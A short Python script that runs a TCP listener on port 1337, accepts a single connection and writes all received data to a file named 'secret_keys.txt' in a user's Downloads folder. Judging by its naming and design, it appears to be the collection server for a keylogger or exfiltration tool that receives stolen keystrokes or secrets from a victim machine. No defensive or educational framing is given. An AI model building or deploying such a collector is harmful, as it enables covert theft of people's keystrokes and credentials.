import socket

log_filename = "C:\\Users\\hyani\\Downloads\\secret_keys.txt"

def create_server(port = 1337):
    server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_socket.bind(("0.0.0.0", port)) 
    server_socket.listen(5)
    print(f"Listening for new connections")
    return server_socket


def accept_client(server_socket):
    client_socket, client_address = server_socket.accept()
    print(f"Connection established with {client_address}")
    return client_socket


if __name__ == "__main__":
    server_soc = create_server()
    soc = accept_client(server_soc)
    with open(log_filename,"w") as file:
        while True:
            rec = soc.recv(1024)
            file.write(rec.decode())
            file.flush()



